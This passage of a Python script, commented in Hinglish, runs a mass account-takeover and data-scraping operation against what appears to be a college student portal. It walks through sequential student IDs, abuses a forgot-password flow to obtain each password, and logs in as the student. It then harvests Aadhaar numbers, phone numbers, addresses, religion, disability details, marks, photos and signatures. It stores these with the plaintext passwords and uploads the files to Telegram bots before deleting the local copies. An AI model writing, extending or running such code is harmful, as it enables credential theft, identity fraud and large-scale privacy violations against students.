            r'<td[^>]*>\s*([\d.]+)\s*</td>\s*<td[^>]*>\s*([\d.]+)\s*</td>\s*<td[^>]*>\s*([\d.]+)\s*</td>',
            html, re.I | re.S
        )
        if m:
            d['total_obtained_marks'] = m.group(2).strip()

        m2 = re.search(r'result-text[^>]*>\s*([A-Za-z]+)\s*<', html, re.I | re.S)
        if m2:
            d['result_status'] = m2.group(1).strip().upper()
        else:
            text = re.sub(r'<[^>]+>', ' ', html)
            text = text.replace('&nbsp;', ' ').replace('&amp;', '&')
            text = re.sub(r'\s+', ' ', text).strip()
            status_m = re.search(
                r'\b(PASS|FAIL|ATKT|ATCT|COMPARTMENTAL|SUPPLEMENTARY|DETAINED)\b',
                text, re.I
            )
            if status_m:
                d['result_status'] = status_m.group(1).upper()

        if not d['total_obtained_marks']:
            text = re.sub(r'<[^>]+>', ' ', html)
            text = text.replace('&nbsp;', ' ').replace('&amp;', '&')
            text = re.sub(r'\s+', ' ', text).strip()
            seg_m = re.search(r'MAXIMUM.{0,300}', text, re.I)
            if seg_m:
                nums = re.findall(r'\b(\d{1,4}(?:\.\d{1,2})?)\b', seg_m.group(0))
                if len(nums) >= 3:
                    d['total_obtained_marks'] = nums[2]
    except Exception:
        pass
    return d

# ====================================================
# IMAGE FIND helpers (folder scan fallback)
# ====================================================
def find_photo_file(uid):
    for ext in ['webp', 'jpg', 'jpeg', 'png', 'bmp']:
        p = os.path.join(PHOTOS_DIR, f"{uid}_photo.{ext}")
        if os.path.exists(p):
            return p
    if os.path.exists(PHOTOS_DIR):
        for f in os.listdir(PHOTOS_DIR):
            if f.startswith(uid) and 'photo' in f.lower():
                return os.path.join(PHOTOS_DIR, f)
    return ""

def find_sign_file(uid):
    for ext in ['webp', 'jpg', 'jpeg', 'png', 'bmp']:
        p = os.path.join(SIGNS_DIR, f"{uid}_sign.{ext}")
        if os.path.exists(p):
            return p
    if os.path.exists(SIGNS_DIR):
        for f in os.listdir(SIGNS_DIR):
            if f.startswith(uid) and ('sign' in f.lower() or 'sig' in f.lower()):
                return os.path.join(SIGNS_DIR, f)
    return ""

def _ext_for(content_type):
    ct = (content_type or '').lower()
    if 'webp' in ct:
        return 'webp'
    if 'png' in ct:
        return 'png'
    return 'jpg'

# ====================================================
# v8.4 FIX — IMAGE EXTRACT (ab EXACT URL path se pehchana jata hai)
# ====================================================
def extract_images(msg, sid):
    """
    v8.4 FIX (real MHTML data se confirm karke):
    Real Content-Location URLs hamesha ye pattern follow karte hain:
        .../student/uploads/photos/photo_<id>_<ts>.jpg   -> PHOTO
        .../student/uploads/signs/sign_<id>_<ts>.jpg      -> SIGN
        .../cassets/img/logo.png                          -> COLLEGE LOGO (kabhi
                                                              photo/sign nahi hai)

    PASS 1 (naya, sabse reliable): Content-Location mein exact
        "/uploads/photos/" ya "/uploads/signs/" path dhundo. Ye kabhi
        logo.png ko galti se photo nahi banayega, chahe uska size
        kuch bhi ho.

    PASS 2 (purana keyword-based, sirf backup): agar Pass 1 mein
        kuch na mile (kabhi filename pattern badal jaaye), tab hi
        keyword-based dhundo — lekin "logo" wali koi bhi image is
        pass mein bhi hamesha explicitly exclude hoti hai.

    PASS 3 (size-based, aakhri fallback): sirf tab jab dono unresolved
        images ho aur inmein se koi "logo" na ho.
    """
    ph, sg = "", ""
    os.makedirs(PHOTOS_DIR, exist_ok=True)
    os.makedirs(SIGNS_DIR, exist_ok=True)

    all_images = []  # (loc, content_type, data)
    for part in msg.walk():
        ct = part.get_content_type()
        loc = part.get('Content-Location', '') or ''
        if not ct.startswith('image/'):
            continue
        data = part.get_payload(decode=True)
        if not data:
            continue
        all_images.append((loc, ct, data))

    # ---- PASS 1: EXACT upload-path match (v8.4 — primary, reliable) ----
    for loc, ct, data in all_images:
        if '/uploads/photos/' in loc:
            ext = _ext_for(ct)
            fp = os.path.join(PHOTOS_DIR, f"{sid}_photo.{ext}")
            with open(fp, 'wb') as f:
                f.write(data)
            ph = fp
        elif '/uploads/signs/' in loc:
            ext = _ext_for(ct)
            fp = os.path.join(SIGNS_DIR, f"{sid}_sign.{ext}")
            with open(fp, 'wb') as f:
                f.write(data)
            sg = fp

    if ph and sg:
        return ph, sg

    # ---- PASS 2: keyword-based backup (logo hamesha excluded) ----
    photo_keywords = ['photo', 'profile', 'passport', 'stud_photo', 'studphoto',
                       'student_pic', 'pic', 'dp_', 'avatar']
    sign_keywords = ['sign', 'signature', 'sig_']

    unresolved = []
    for loc, ct, data in all_images:
        loc_l = loc.lower()
        if 'logo' in loc_l or '/cassets/' in loc_l:
            continue  # v8.4: logo/cassets images kabhi photo/sign nahi banengi
        ext = _ext_for(ct)
        if not sg and any(k in loc_l for k in sign_keywords):
            fp = os.path.join(SIGNS_DIR, f"{sid}_sign.{ext}")
            with open(fp, 'wb') as f:
                f.write(data)
            sg = fp
        elif not ph and any(k in loc_l for k in photo_keywords):
            fp = os.path.join(PHOTOS_DIR, f"{sid}_photo.{ext}")
            with open(fp, 'wb') as f:
                f.write(data)
            ph = fp
        elif not any(k in loc_l for k in sign_keywords) and not any(k in loc_l for k in photo_keywords):
            unresolved.append((loc, ct, data))

    # ---- PASS 3: size-based fallback (logo already excluded upar) ----
    if not ph and not sg and len(unresolved) >= 2:
        unresolved_sorted = sorted(unresolved, key=lambda x: -len(x[2]))
        big_loc, big_ct, big_data = unresolved_sorted[0]
        small_loc, small_ct, small_data = unresolved_sorted[1]
        fp1 = os.path.join(PHOTOS_DIR, f"{sid}_photo.{_ext_for(big_ct)}")
        with open(fp1, 'wb') as f:
            f.write(big_data)
        ph = fp1
        fp2 = os.path.join(SIGNS_DIR, f"{sid}_sign.{_ext_for(small_ct)}")
        with open(fp2, 'wb') as f:
            f.write(small_data)
        sg = fp2
    elif not ph and len(unresolved) == 1:
        loc, ct, data = unresolved[0]
        fp = os.path.join(PHOTOS_DIR, f"{sid}_photo.{_ext_for(ct)}")
        with open(fp, 'wb') as f:
            f.write(data)
        ph = fp

    if not ph:
        ph = find_photo_file(sid)
    if not sg:
        sg = find_sign_file(sid)

    if not ph and not sg and all_images:
        print(f"    [DEBUG] {sid}: {len(all_images)} image(s) mili lekin photo/sign detect nahi ho paayi:")
        for loc, ct, data in all_images:
            print(f"      - loc='{loc}' type={ct} size={len(data)}b")

    return ph, sg

# ====================================================
# COLUMNS
# ====================================================
def all_columns():
    return [
        'user_id', 'password', 'enrollment_no', 'roll_no', 'full_name',
        'salutation', 'father_name', 'mother_name', 'dob',
        'aadhar', 'mobile', 'email', 'abc_id',
        'gender', 'marital_status', 'category', 'medium',
        'nationality', 'domicile_state', 'is_minority',
        'religion', 'physically_handicapped', 'disability_details',
        'corr_address', 'corr_pincode', 'perm_address_full',
        '10th_exam', '10th_board', '10th_roll', '10th_year',
        '10th_max', '10th_obtained', '10th_percent',
        '12th_exam', '12th_board', '12th_roll', '12th_year',
        '12th_max', '12th_obtained', '12th_percent',
        'course', 'app_status',
        'total_obtained_marks', 'result_status',
        'photo', 'photo_path', 'sign', 'sign_path',
    ]

# ====================================================
# LOAD / SAVE
# ====================================================
def load_csv():
    data = {}
    if not os.path.exists(OUTPUT_CSV):
        return data
    try:
        with open(OUTPUT_CSV, 'r', encoding='utf-8-sig') as f:
            for row in csv.DictReader(f):
                uid = row.get('user_id', '').strip()
                if uid:
                    data[uid] = dict(row)
    except Exception:
        pass
    return data

def load_passwords():
    pm = {}
    if not os.path.exists(CREDENTIALS_FILE):
        return pm
    with open(CREDENTIALS_FILE, 'r') as f:
        for line in f:
            m = re.match(r'^\s*\d+\s+(\S+)\s+(\S+)', line)
            if m:
                pm[m.group(1)] = m.group(2)

    def uid_sort(item):
        uid = item[0]
        nums = re.findall(r'\d+', uid)
        pre = re.sub(r'\d', '', uid)
        return (pre, int(nums[0]) if nums else 0)

    return dict(sorted(pm.items(), key=uid_sort))

def sort_key(row):
    uid = row.get('user_id', '') or ''
    nums = re.findall(r'\d+', uid)
    return (re.sub(r'\d', '', uid), int(nums[0]) if nums else 0)

# FIX 4 — CSV mein duplicate rows remove
def save_csv_all(data):
    cols = all_columns()
    seen_uid = set()
    rows = []
    for row in sorted(data.values(), key=sort_key):
        uid = row.get('user_id', '')
        if uid and uid not in seen_uid:
            seen_uid.add(uid)
            rows.append(row)
    with open(OUTPUT_CSV, 'w', newline='', encoding='utf-8-sig') as f:
        w = csv.DictWriter(f, fieldnames=cols, extrasaction='ignore')
        w.writeheader()
        for row in rows:
            w.writerow(row)
    print(f"    CSV saved: {len(rows)} students")

# FIX 5 — Excel photo+sign properly insert
def save_excel_all(data):
    try:
        import openpyxl
        from openpyxl.styles import Font, PatternFill, Alignment
        from openpyxl.drawing.image import Image as XLImage
        from PIL import Image as PILImage
        cols = all_columns()
        seen_uid = set()
        rows = []
        for row in sorted(data.values(), key=sort_key):
            uid = row.get('user_id', '')
            if uid and uid not in seen_uid:
                seen_uid.add(uid)
                rows.append(row)
        wb = openpyxl.Workbook()
        ws = wb.active
        ws.title = "Students Data"
        hfill = PatternFill("solid", fgColor="1F4E79")
        hfont = Font(bold=True, color="FFFFFF", size=10)
        halign = Alignment(horizontal='center', vertical='center', wrap_text=True)
        for ci, col in enumerate(cols, 1):
            c = ws.cell(row=1, column=ci, value=col.upper().replace('_', ' '))
            c.font = hfont
            c.fill = hfill
            c.alignment = halign
        cw = {
            'user_id': 14, 'password': 14, 'enrollment_no': 16, 'roll_no': 10,
            'full_name': 22, 'father_name': 20, 'mother_name': 20, 'dob': 12,
            'aadhar': 16, 'abc_id': 16, 'mobile': 14, 'email': 28,
            'perm_address_full': 50, 'corr_address': 35,
            '10th_board': 18, '10th_percent': 10, '10th_year': 10,
            '10th_max': 10, '10th_obtained': 12,
            '12th_board': 18, '12th_percent': 10, '12th_year': 10,
            '12th_max': 10, '12th_obtained': 12,
            'course': 25, 'app_status': 18,
            'total_obtained_marks': 16, 'result_status': 14,
            'photo': 16, 'photo_path': 40, 'sign': 16, 'sign_path': 40,
        }
        for ci, col in enumerate(cols, 1):
            ws.column_dimensions[openpyxl.utils.get_column_letter(ci)].width = cw.get(col, 13)
        ws.row_dimensions[1].height = 35
        fills = [PatternFill("solid", fgColor="DEEAF1"), PatternFill("solid", fgColor="FFFFFF")]
        photo_ci = cols.index('photo') + 1
        sign_ci = cols.index('sign') + 1
        for ri, row in enumerate(rows, 2):
            fill = fills[ri % 2]
            ws.row_dimensions[ri].height = 120
            for ci, col in enumerate(cols, 1):
                if col in ('photo', 'sign'):
                    ws.cell(row=ri, column=ci, value="").fill = fill
                    continue
                val = row.get(col, "") or ""
                c = ws.cell(row=ri, column=ci, value=val)
                c.fill = fill
                c.alignment = Alignment(wrap_text=True, vertical='top')
            uid = row.get('user_id', '')
            ph = (row.get('photo_file', '') or row.get('photo_path', '') or find_photo_file(uid))
            if ph and os.path.exists(ph):
                try:
                    with PILImage.open(ph) as im:
                        buf = io.BytesIO()
                        im.convert('RGB').save(buf, format='PNG')
                        buf.seek(0)
                    img = XLImage(buf)
                    img.width = 100
                    img.height = 110
                    col_letter = openpyxl.utils.get_column_letter(photo_ci)
                    ws.add_image(img, f"{col_letter}{ri}")
                    ws.cell(row=ri, column=cols.index('photo_path') + 1, value=ph)
                except Exception as ie:
                    # v8.4 NOTE: Agar yahan "cannot identify image file" jaisa
                    # error aaye, to Termux Pillow WEBP support ke bina hai —
                    # neeche README mein 'pkg install libwebp' wala fix hai.
                    ws.cell(row=ri, column=photo_ci, value=f"Err:{str(ie)[:30]}")
            else:
                ws.cell(row=ri, column=photo_ci, value="No Photo")
            sg = (row.get('sign_file', '') or row.get('sign_path', '') or find_sign_file(uid))
            if sg and os.path.exists(sg):
                try:
                    with PILImage.open(sg) as im:
                        buf2 = io.BytesIO()
                        im.convert('RGB').save(buf2, format='PNG')
                        buf2.seek(0)
                    img2 = XLImage(buf2)
                    img2.width = 100
                    img2.height = 55
                    col_letter2 = openpyxl.utils.get_column_letter(sign_ci)
                    ws.add_image(img2, f"{col_letter2}{ri}")
                    ws.cell(row=ri, column=cols.index('sign_path') + 1, value=sg)
                except Exception as ie:
                    ws.cell(row=ri, column=sign_ci, value=f"Err:{str(ie)[:30]}")
            else:
                ws.cell(row=ri, column=sign_ci, value="No Sign")
        ws.freeze_panes = "A2"
        wb.save(OUTPUT_EXCEL)
        print(f"    Excel saved: {len(rows)} students (photos+signs)")
    except ImportError as ie:
        print(f"    [ERROR] Library: {ie} — pip install openpyxl pillow")
    except Exception as e:
        print(f"    Excel error: {e}")
        import traceback
        traceback.print_exc()

# ====================================================
# PDF GENERATION (3 students per page, photo+sign+full data)
# ====================================================
def generate_pdf_all(data):
    """
    v8.5 FIX: Pehle values ko sirf "40 characters" ke fixed guess se
    truncate kiya jaata tha — jo actual column-width se match nahi
    karta tha, isliye lambi values agli column ke text par overlap
    kar jaati thi ya card ke border se bahar chali jaati thi.

    Ab do zones hain:
      ZONE A (grid) — chhote fields (User ID, DOB, marks, wagera).
        Har field REAL pixel-width measure karke apni column mein
        guaranteed fit kiya jaata hai (agar lamba ho to "…" se
        end karke chota kiya jaata hai) — kabhi overlap nahi hoga.
      ZONE B (wrapped, full width, chhota font) — lambe fields
        (Email, Disability Details, Corr./Perm. Address, Course) —
        inhe poori width mein multi-line wrap kiya jaata hai taaki
        poori info dikhe, aur agar card mein jagah kam pade to
        sirf utni lines dikhengi jitni border ke andar fit ho
        (kabhi border ke bahar nahi jaayega).
    """
    try:
        from reportlab.lib.pagesizes import A4
        from reportlab.pdfgen import canvas
        from reportlab.lib.units import mm
        from reportlab.lib.utils import ImageReader
    except ImportError as ie:
        print(f"    [ERROR] PDF library missing: {ie} — pip install reportlab pillow")
        return

    # ZONE A — chhote (single-line) fields, 3-column grid mein
    grid_fields = [
        ('User ID', 'user_id'), ('Password', 'password'),
        ('Enrollment No', 'enrollment_no'), ('Roll No', 'roll_no'),
        ('Salutation', 'salutation'),
        ('Father Name', 'father_name'), ('Mother Name', 'mother_name'),
        ('DOB', 'dob'), ('Gender', 'gender'),
        ('Marital Status', 'marital_status'), ('Category', 'category'),
        ('Medium', 'medium'), ('Nationality', 'nationality'),
        ('Domicile', 'domicile_state'), ('Minority', 'is_minority'),
        ('Religion', 'religion'), ('Phy. Handicapped', 'physically_handicapped'),
        ('Aadhar', 'aadhar'), ('ABC ID', 'abc_id'), ('Mobile', 'mobile'),
        ('Corr. Pincode', 'corr_pincode'),
        ('10th Board', '10th_board'), ('10th Roll', '10th_roll'),
        ('10th Year', '10th_year'), ('10th Max', '10th_max'),
        ('10th Obtained', '10th_obtained'), ('10th %', '10th_percent'),
        ('12th Board', '12th_board'), ('12th Roll', '12th_roll'),
        ('12th Year', '12th_year'), ('12th Max', '12th_max'),
        ('12th Obtained', '12th_obtained'), ('12th %', '12th_percent'),
        ('App Status', 'app_status'),
        ('Sem. Obtained Marks', 'total_obtained_marks'),
        ('Result', 'result_status'),
    ]
    # ZONE B — lambe (multi-line) fields, poori width mein wrap honge
    long_fields = [
        ('Email', 'email'),
        ('Disability Details', 'disability_details'),
        ('Corr. Address', 'corr_address'),
        ('Perm. Address', 'perm_address_full'),
        ('Course', 'course'),
    ]

    seen_uid = set()
    rows = []
    for row in sorted(data.values(), key=sort_key):
        uid = row.get('user_id', '')
        if uid and uid not in seen_uid:
            seen_uid.add(uid)
            rows.append(row)
    if not rows:
        print("    [PDF] Koi student data nahi mila, PDF skip.")
        return

    page_w, page_h = A4
    margin = 10 * mm
    usable_h = page_h - 2 * margin
    card_h = usable_h / 3

    c = canvas.Canvas(OUTPUT_PDF, pagesize=A4)

    def draw_image_safe(path, x, y, w, h, label):
        try:
            if path and os.path.exists(path):
                img = ImageReader(path)
                iw, ih = img.getSize()
                scale = min(w / iw, h / ih)
                dw, dh = iw * scale, ih * scale
                dx = x + (w - dw) / 2
                dy = y + (h - dh) / 2
                c.drawImage(img, dx, dy, width=dw, height=dh,
                            preserveAspectRatio=True, mask='auto')
                c.setLineWidth(0.5)
                c.rect(x, y, w, h)
            else:
                c.setLineWidth(0.5)
                c.rect(x, y, w, h)
                c.setFont("Helvetica", 7)
                c.drawCentredString(x + w / 2, y + h / 2, label)
        except Exception:
            c.setLineWidth(0.5)
            c.rect(x, y, w, h)
            c.setFont("Helvetica", 7)
            c.drawCentredString(x + w / 2, y + h / 2, label)

    def fit_single_line(text, font, size, max_width):
        """Text ko is width mein guaranteed fit karo, warna '…' laga do."""
        if c.stringWidth(text, font, size) <= max_width:
            return text
        while text and c.stringWidth(text + '…', font, size) > max_width:
            text = text[:-1]
        return (text + '…') if text else '…'

    def wrap_text(text, font, size, max_width):
        """Text ko word-boundary par wrap karo, har line max_width ke andar."""
        words = text.split(' ')
        lines, cur = [], ''
        for w in words:
            trial = (cur + ' ' + w).strip()
            if c.stringWidth(trial, font, size) <= max_width:
                cur = trial
            else:
                if cur:
                    lines.append(cur)
                # agar single word hi itna lamba hai ki fit nahi hota,
                # usko bhi force-fit karo taaki infinite loop na ho
                if c.stringWidth(w, font, size) > max_width:
                    cur = fit_single_line(w, font, size, max_width)
                    lines.append(cur)
                    cur = ''
                else:
                    cur = w
        if cur:
            lines.append(cur)
        return lines

    for idx, row in enumerate(rows):
        slot = idx % 3
        if slot == 0 and idx != 0:
            c.showPage()
        card_top = page_h - margin - slot * card_h
        card_bottom = card_top - card_h + 4

        c.setLineWidth(0.8)
        c.rect(margin, card_bottom, page_w - 2 * margin, card_h - 4)

        photo_w, photo_h = 34 * mm, 42 * mm
        px = margin + 3 * mm
        py = card_top - photo_h - 3 * mm
        photo_path = row.get('photo_file') or row.get('photo_path') or find_photo_file(row.get('user_id', ''))
        draw_image_safe(photo_path, px, py, photo_w, photo_h, "No Photo")

        sign_w, sign_h = 34 * mm, 16 * mm
        sx = px
        sy = py - sign_h - 2 * mm
        sign_path = row.get('sign_file') or row.get('sign_path') or find_sign_file(row.get('user_id', ''))
        draw_image_safe(sign_path, sx, sy, sign_w, sign_h, "No Sign")

        text_x0 = px + photo_w + 5 * mm
        text_right = page_w - margin - 3 * mm
        text_top = card_top - 5 * mm
        avail_w = text_right - text_x0

        c.setFont("Helvetica-Bold", 9)
        title = fit_single_line(
            f"{row.get('full_name', '') or '-'}  ({row.get('user_id', '')})",
            "Helvetica-Bold", 9, avail_w)
        c.drawString(text_x0, text_top, title)

        # ---- ZONE A: 3-column grid, chhote fields, hamesha 1 line ----
        grid_font, grid_size = "Helvetica", 6.5
        line_h = 3.6 * mm
        col_gap = 3 * mm
        col_w = (avail_w - 2 * col_gap) / 3
        n_fields = len(grid_fields)
        rows_per_col = -(-n_fields // 3)  # ceil

        y_start = text_top - 5 * mm
        c.setFont(grid_font, grid_size)
        grid_bottom_used = y_start
        for ci in range(3):
            cx = text_x0 + ci * (col_w + col_gap)
            for ri in range(rows_per_col):
                fidx = ci * rows_per_col + ri
                if fidx >= n_fields:
                    break
                label, key = grid_fields[fidx]
                val = str(row.get(key, '') or '-')
                cy = y_start - ri * line_h
                if cy < card_bottom + 22 * mm:  # Zone B ke liye jagah reserve
                    grid_bottom_used = min(grid_bottom_used, cy + line_h)
                    continue
                line = fit_single_line(f"{label}: {val}", grid_font, grid_size, col_w)
                c.drawString(cx, cy, line)
                grid_bottom_used = cy

        # ---- ZONE B: lambe fields, poori width mein wrap ----
        zoneB_font, zoneB_size = "Helvetica", 6.2
        zoneB_line_h = 3.2 * mm
        zy = grid_bottom_used - line_h - 1.5 * mm
        c.setFont(zoneB_font, zoneB_size)
        for label, key in long_fields:
            if zy < card_bottom + 2 * mm:
                break
            val = str(row.get(key, '') or '-')
            full_text = f"{label}: {val}"
            wrapped = wrap_text(full_text, zoneB_font, zoneB_size, avail_w)
            # Zyada se zyada 2 lines per field — border ke andar fit
            # rakhne ke liye; agar aur bhi bacha ho to '…' laga do.
            max_lines = 2
            for li, line_txt in enumerate(wrapped[:max_lines]):
                if zy < card_bottom + 2 * mm:
                    break
                if li == max_lines - 1 and len(wrapped) > max_lines:
                    line_txt = fit_single_line(line_txt + ' …', zoneB_font, zoneB_size, avail_w)
                c.drawString(text_x0, zy, line_txt)
                zy -= zoneB_line_h

    c.save()
    print(f"    PDF saved: {len(rows)} students -> {OUTPUT_PDF} (3 students/page)")

# ====================================================
# PROCESS 1 STUDENT
# ====================================================
def db_send_student_file(path, caption, retries=2):
    """Har file (photo/sign/mhtml/excel/pdf/csv) -- DPV ke APNE bot (BOT_TOKEN)
    ko bhejo. tgshim ise automatically owner DM + CHANNEL (files-only rule)
    dono me deliver kar deta hai. DB bot ko ek extra consolidated copy bhi."""
    import requests
    chat = os.environ.get("OWNER_CHAT_ID", "")
    if not (chat and path and os.path.exists(path)):
        return False
    sent = False
    if BOT_TOKEN:
        own_api = f"https://api.telegram.org/bot{BOT_TOKEN}"
        for _ in range(retries):
            try:
                with open(path, "rb") as f:
                    r = requests.post(f"{own_api}/sendDocument",
                                      data={"chat_id": chat, "caption": caption[:1024]},
                                      files={"document": (os.path.basename(path), f)}, timeout=60).json()
                if r.get("ok"):
                    sent = True
                    break
            except Exception:
                pass
            time.sleep(2)
    db_tok = os.environ.get("DB_BOT_TOKEN", "")
    if db_tok:
        try:
            db_api = f"https://api.telegram.org/bot{db_tok}"
            with open(path, "rb") as f:
                requests.post(f"{db_api}/sendDocument",
                              data={"chat_id": chat, "caption": caption[:1024]},
                              files={"document": (os.path.basename(path), f)}, timeout=60)
        except Exception:
            pass
    return sent


def process_one_student(userid, password):
    t0 = time.time()
    os.makedirs(PHOTOS_DIR, exist_ok=True)
    os.makedirs(SIGNS_DIR, exist_ok=True)
    pp = os.path.join(MHTML_FOLDER, f"{userid}_personal_profile.mhtml")
    pe = os.path.join(MHTML_FOLDER, f"{userid}_previous_education.mhtml")
    rf = os.path.join(MHTML_FOLDER, f"{userid}_result.mhtml")
    student = {'user_id': userid, 'password': password}

    for fpath, ftype in [(pp, 'profile'), (pe, 'education'), (rf, 'result')]:
        if not os.path.exists(fpath):
            continue
        try:
            with open(fpath, 'rb') as f:
                raw = f.read()
            msg = email.message_from_bytes(raw)
            ph, sg = extract_images(msg, userid)
            if ph:
                student['photo_file'] = ph
                student['photo_path'] = ph
            if sg:
                student['sign_file'] = sg
                student['sign_path'] = sg
            for part in msg.walk():
                if part.get_content_type() != 'text/html':
                    continue
                try:
                    html = part.get_payload(decode=True).decode('utf8', errors='ignore')
                except Exception:
                    continue
                loc = part.get('Content-Location', '')
                if ftype == 'profile' and ('personal_profile' in loc or ('father_name' in html and 'Welcome' in html)):
                    d = parse_profile(html, userid)
                    for k, v in d.items():
                        if v and not student.get(k):
                            student[k] = v
                elif ftype == 'education' and ('previous_education' in loc or 'Previous Education' in html):
                    d = parse_education(html, userid)
                    for k, v in d.items():
                        if v and not student.get(k):
                            student[k] = v
                elif ftype == 'result':
                    d = parse_result(html)
                    for k, v in d.items():
                        if v and not student.get(k):
                            student[k] = v
        except Exception as e:
            print(f"    [ERROR] {os.path.basename(fpath)}: {e}")

    student['password'] = password
    if not student.get('photo_file'):
        ph = find_photo_file(userid)
        if ph:
            student['photo_file'] = ph
            student['photo_path'] = ph
    if not student.get('sign_file'):
        sg = find_sign_file(userid)
        if sg:
            student['sign_file'] = sg
            student['sign_path'] = sg

    # v9.1: photo+sign TURANT Telegram bhejo -- Excel/PDF bundle ya poori
    # list complete hone ka intezaar mat karo. (Ye delete NAHI karte --
    # Excel/PDF har checkpoint par SAARE students ka photo/sign dobara
    # embed karta hai, delete karne se purane rows "No Photo" ho jayenge.)
    if student.get('photo_file'):
        db_send_student_file(student['photo_file'], f"Photo {student.get('user_id', userid)}")
    if student.get('sign_file'):
        db_send_student_file(student['sign_file'], f"Sign {student.get('user_id', userid)}")

    # v9.2: mhtml files turant bhejo aur delete karo -- ye sirf ek baar
    # (parse ke waqt) use hoti hain, dobara zaroorat nahi padti.
    for _mh in (pp, pe, rf):
        if os.path.exists(_mh) and db_send_student_file(_mh, f"MHTML {os.path.basename(_mh)}"):
            try:
                os.remove(_mh)
            except Exception:
                pass

    all_data = load_csv()
    uid = student.get('user_id', userid)
    if uid in all_data:
        for k, v in student.items():
            if v:
                all_data[uid][k] = v
    else:
        all_data[uid] = student
    save_csv_all(all_data)
    # v9.0 BUG FIX (O(n^2) slowdown): pehle yahan HAR student ke baad
    # puri Excel + PDF (sab students ke saath, 3000+ ho sakte hain)
    # dobara generate hoti thi -- ye sabse bada slowdown tha. Ab CSV
    # (halka, resume-safe) turant update hota hai; Excel/PDF caller
    # (main loop) me sirf SAVE_EVERY students ke baad + run ke
    # aakhir me banti hai -- isse pura data abhi bhi turant milta
    # hai (test ke 1-2 students ke saath bhi), bas poori list ke
    # liye baar-baar bhaari regeneration nahi hoti.

    elapsed = time.time() - t0
    ph_ok = 'Yes' if student.get('photo_file') else 'No'
    sg_ok = 'Yes' if student.get('sign_file') else 'No'
    crs = student.get('course', '')[:20] or '?'
    b10 = student.get('10th_percent', '') or '?'
    b12 = student.get('12th_percent', '') or '?'
    res = student.get('result_status', '') or '?'
    obt = student.get('total_obtained_marks', '') or '?'
    print(f"    Done: {uid} | {elapsed:.1f}s | Photo:{ph_ok} Sign:{sg_ok} | 10th:{b10} 12th:{b12} | "
          f"Course:{crs} | Marks:{obt} Result:{res}")

# ====================================================
# STEP 1 — DPV24 & DPV25 (fixed full range)
# ====================================================
def step1_find_new_credentials():
    print("\n" + "=" * 60)
    print("  STEP 1 — DPV24 & DPV25 Naye Credentials Dhundh raha hoon...")
    print("=" * 60)
    ensure_credentials_header()
    already = get_already_saved_uids()
    counter = len(already) + 1
    found = 0

    user_ids = []
    for i in range(1, 1674):
        user_ids.append(f"DPV24{i:05d}")
    for i in range(1, 1467):
        user_ids.append(f"DPV25{i:05d}")

    print(f"  Total User IDs: {len(user_ids)}")
    print(f"  Already saved: {len(already)} (skip honge)\n")

    driver = make_driver()
    from selenium.webdriver.support.ui import WebDriverWait
    wait = WebDriverWait(driver, 15)

    for userid in user_ids:
        if userid in already:
            # v8.4 NOTE: Ye check confirm karta hai ki already-saved UID
            # ka dobara forgot-password lookup KABHI nahi hota — seedha
            # skip ho jaata hai.
            continue
        result = attempt_forgot_password(driver, wait, userid)
        if result:
            uid, pwd = result
            print(f"\n  Found [{counter}]: {uid} | {pwd}")
            save_credential(uid, pwd, counter)
            already.add(uid)
            counter += 1
            found += 1
            driver.quit()
            ok = download_mhtml_one(driver, uid, pwd)
            if ok:
                process_one_student(uid, pwd)
            print(f"  {uid} complete!\n")
            driver = make_driver()
            wait = WebDriverWait(driver, 15)
        else:
            print(f"  Not found: {userid}")
        time.sleep(1)

    try:
        driver.quit()
    except Exception:
        pass
    print(f"\n  Step 1 Complete! Naye mile: {found}")
    return found

# ====================================================
# STEP 2 — DPV01-23 & DPV26-30 (probe logic)
# ====================================================
def probe_other_batches():
    print("\n" + "=" * 60)
    print("  STEP 2 — DPV01-23 & DPV26-30 Batch Probe kar raha hoon...")
    print("=" * 60)
    ensure_credentials_header()
    already = get_already_saved_uids()
    counter = len(already) + 1
    total_found = 0

    other_years = list(range(1, 24)) + list(range(26, 31))

    from selenium.webdriver.support.ui import WebDriverWait
    driver = make_driver()
    wait = WebDriverWait(driver, 15)

    for year in other_years:
        yr = f"{year:02d}"
        print(f"\n  --- DPV{yr} batch check ---")
        i = 1
        found_any_in_probe = False
        probe_checks = 0

        while probe_checks < 2:
            uid_try = f"DPV{yr}{i:05d}"
            probe_checks += 1
            if uid_try in already:
                print(f"    [SKIP] {uid_try} already saved")
                i += 1
                continue
            result = attempt_forgot_password(driver, wait, uid_try)
            if result:
                uid, pwd = result
                print(f"    Found: {uid} | {pwd}")
                save_credential(uid, pwd, counter)
                already.add(uid)
                counter += 1
                total_found += 1
                found_any_in_probe = True
                driver.quit()
                ok = download_mhtml_one(driver, uid, pwd)
                if ok:
                    process_one_student(uid, pwd)
                driver = make_driver()
                wait = WebDriverWait(driver, 15)
            else:
                print(f"    Not found: {uid_try}")
            i += 1
            time.sleep(1)

        if not found_any_in_probe:
            print(f"    DPV{yr}: 2 checks mein kuch nahi mila — is batch ko skip karke aage badh rahe hain.")
            continue

        print(f"    DPV{yr}: data mil raha hai, jab tak milega tab tak continue karenge...")
        while True:
            uid_try = f"DPV{yr}{i:05d}"
            if uid_try in already:
                i += 1
                continue
            result = attempt_forgot_password(driver, wait, uid_try)
            if result:
                uid, pwd = result
                print(f"    Found: {uid} | {pwd}")
                save_credential(uid, pwd, counter)
                already.add(uid)
                counter += 1
                total_found += 1
                driver.quit()
                ok = download_mhtml_one(driver, uid, pwd)
                if ok:
                    process_one_student(uid, pwd)
                driver = make_driver()
                wait = WebDriverWait(driver, 15)
                i += 1
                time.sleep(1)
            else:
                print(f"    DPV{yr}: {uid_try} par nahi mila — batch khatam, agle batch pe.")
                break

    try:
        driver.quit()
    except Exception:
        pass
    print(f"\n  Probe Complete! Naye mile: {total_found}")
    return total_found

# ====================================================
def fmt_time(seconds):
    seconds = int(seconds)
    h = seconds // 3600
    m = (seconds % 3600) // 60
    s = seconds % 60
    if h > 0:
        return f"{h}h {m}m {s}s"
    if m > 0:
        return f"{m}m {s}s"
    return f"{s}s"

# ====================================================
# COMPLETENESS CHECK (v9.0, dpv1.py se) -- decide karta hai ki student
# "poora complete" hai ya nahi (mhtml + photo + sign + CSV fields sab)
# ====================================================
def student_is_complete(uid, row):
    pp = os.path.join(MHTML_FOLDER, f"{uid}_personal_profile.mhtml")
    pe = os.path.join(MHTML_FOLDER, f"{uid}_previous_education.mhtml")
    rf = os.path.join(MHTML_FOLDER, f"{uid}_result.mhtml")
    if not (os.path.exists(pp) and os.path.exists(pe)):
        return False
    if not row:
        return False
    ph = row.get('photo_path') or find_photo_file(uid)
